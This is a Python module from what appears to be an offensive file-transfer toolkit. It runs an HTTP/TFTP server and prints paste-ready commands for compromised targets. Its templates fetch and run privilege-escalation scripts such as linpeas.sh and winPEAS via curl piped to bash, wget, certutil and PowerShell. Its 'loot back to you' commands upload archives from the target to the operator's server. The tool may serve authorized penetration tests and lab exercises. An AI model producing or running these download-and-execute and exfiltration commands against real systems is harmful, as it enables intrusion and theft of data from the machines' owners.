"""Server orchestration: bring up HTTP (+ optional TFTP), print the paste-ready
commands for this exact instance, then serve until Ctrl-C or --duration.

Fully non-interactive: no prompts anywhere on this path.
"""
from __future__ import annotations

import os
import time

from . import display as d
from .constants import default_upload_dir
from .httpd import build_server, serve_forever
from .models import ServeConfig
from .tftpd import TftpServer
from .translog import TransferLog

STATUS_COLOR = {"200": d.GRN, "201": d.GRN, "304": d.DIM, "401": d.YEL,
                "403": d.YEL, "404": d.YEL, "500": d.RED}


def _echo(t) -> None:
    col = STATUS_COLOR.get(str(t.status), d.DIM)
    arrow = "→" if t.direction == "GET" else "←"
    print(f"  {d.DIM(t.when)}  {col(str(t.status)):<4} {t.proto:<4} "
          f"{arrow} {d.WHT(t.client):<15} {t.path}  {d.DIM(str(t.size) + 'B')}")


def list_root(root: str, limit: int = 12) -> list[str]:
    try:
        names = sorted(os.listdir(root))
    except OSError:
        return []
    return names[:limit]


def run_serve(cfg: ServeConfig, duration: float = 0.0) -> int:
    root = os.path.abspath(cfg.root)
    if not os.path.isdir(root):
        d.bad(f"toolkit dir not found: {root}")
        d.cmd_block("fix", [f"mkdir -p {root}",
                            f"export MARKSERVE_ROOT={root}",
                            "markserve inventory"])
        return 2

    cfg.root = root
    if cfg.allow_upload and not cfg.upload_dir:
        cfg.upload_dir = default_upload_dir()

    log = TransferLog(cfg.logfile, echo=_echo)

    try:
        server = build_server(cfg, log)
    except OSError as exc:
        d.bad(f"cannot bind {cfg.bind}:{cfg.port} — {exc}")
        d.info("pick another port with --port, or free the current one")
        log.close()
        return 2

    tftp = None
    if cfg.tftp:
        tftp = TftpServer(root=root, bind=cfg.bind, port=cfg.tftp_port,
                          allow_write=cfg.tftp_write,
                          upload_dir=cfg.upload_dir, log=log)
        try:
            tftp.start()
        except OSError as exc:
            d.warn(f"TFTP not started on {cfg.tftp_port} — {exc}")
            d.info("port 69 needs root; try: sudo markserve serve --tftp  (or --tftp-port 6969)")
            tftp = None

    serve_forever(server)

    _print_status(cfg, tftp is not None)
    if not cfg.exam:
        _print_quick_commands(cfg)

    print(f"\n  {d.DIM('── transfers ' + '─' * 48)}")
    started = time.time()
    try:
        while True:
            time.sleep(0.3)
            if duration and (time.time() - started) >= duration:
                break
    except KeyboardInterrupt:
        print()
    finally:
        server.shutdown()
        server.server_close()
        if tftp:
            tftp.stop()

    _print_summary(log, cfg)
    log.close()
    return 0


def _print_status(cfg: ServeConfig, tftp_up: bool) -> None:
    d.section("MARKSERVE — TRANSFER HUB")
    d.kv("root", cfg.root)
    d.kv("http", f"http://{cfg.lhost}:{cfg.port}/   "
                 f"{d.DIM('(bound ' + cfg.bind + ')')}")
    d.kv("auth", d.GRN(f"basic {cfg.username}:{cfg.password}")
         if cfg.auth_enabled else d.DIM("none"))
    d.kv("upload", (d.GRN("enabled → " + cfg.upload_dir) if cfg.allow_upload
                    else d.DIM("disabled (use --upload to pull loot back)")))
    d.kv("tftp", d.GRN(f"udp/{cfg.tftp_port} "
                       f"{'rw' if cfg.tftp_write else 'ro'}") if tftp_up else d.DIM("off"))
    d.kv("log", cfg.logfile or d.DIM("none"))

    files = list_root(cfg.root)
    if files:
        d.kv("serving", d.DIM(", ".join(files)))


def _print_quick_commands(cfg: ServeConfig) -> None:
    lh, p = cfg.lhost, cfg.port
    auth_curl = f" -u {cfg.username}:{cfg.password}" if cfg.auth_enabled else ""
    auth_note = (f"  # creds {cfg.username}:{cfg.password}" if cfg.auth_enabled else "")

    d.cmd_block("linux target — pull a tool", [
        f"wget{' --user=' + cfg.username + ' --password=' + cfg.password if cfg.auth_enabled else ''}"
        f" http://{lh}:{p}/linpeas.sh -O /tmp/l.sh && chmod +x /tmp/l.sh && /tmp/l.sh",
        f"curl -s{auth_curl} http://{lh}:{p}/linpeas.sh | bash{auth_note}",
    ])
    d.cmd_block("windows target — pull a tool", [
        f"certutil -urlcache -split -f http://{lh}:{p}/winPEASx64.exe %TEMP%\\wp.exe & %TEMP%\\wp.exe",
        f"powershell -c \"iwr http://{lh}:{p}/winPEASx64.exe -OutFile $env:TEMP\\wp.exe\"",
    ])
    if cfg.allow_upload:
        d.cmd_block("loot back to you", [
            f"curl -s{auth_curl} -X POST --data-binary @/tmp/loot.tar 'http://{lh}:{p}/upload?name=loot.tar'",
            f"curl -s{auth_curl} -T /tmp/loot.tar http://{lh}:{p}/loot.tar",
            f"powershell -c \"(New-Object Net.WebClient).UploadFile("
            f"'http://{lh}:{p}/upload?name=loot.zip','C:\\Windows\\Temp\\loot.zip')\"",
        ])
    print(f"\n  {d.DIM('full command set:')} markserve cheatsheet --lhost {lh} --port {p}")


def _print_summary(log: TransferLog, cfg: ServeConfig) -> None:
    records = log.records()
    d.section("TRANSFER SUMMARY")
    if not records:
        d.info("no transfers were served this session")
        return
    down = [r for r in records if r.direction == "GET"]
    up = [r for r in records if r.direction in ("PUT", "POST")]
    d.kv("served", f"{len(down)} download(s), {sum(r.size for r in down)} bytes")
    d.kv("received", f"{len(up)} upload(s), {sum(r.size for r in up)} bytes")
    hosts = sorted({r.client for r in records})
    d.kv("clients", ", ".join(hosts))
    print()
    rows = [[d.DIM(r.when), r.proto, r.direction, d.WHT(r.client),
             r.path, str(r.size), r.status] for r in records[-25:]]
    d.table(rows, ["when", "proto", "dir", "client", "path", "bytes", "status"])
    if cfg.logfile:
        print(f"\n  {d.DIM('log →')} {cfg.logfile}")
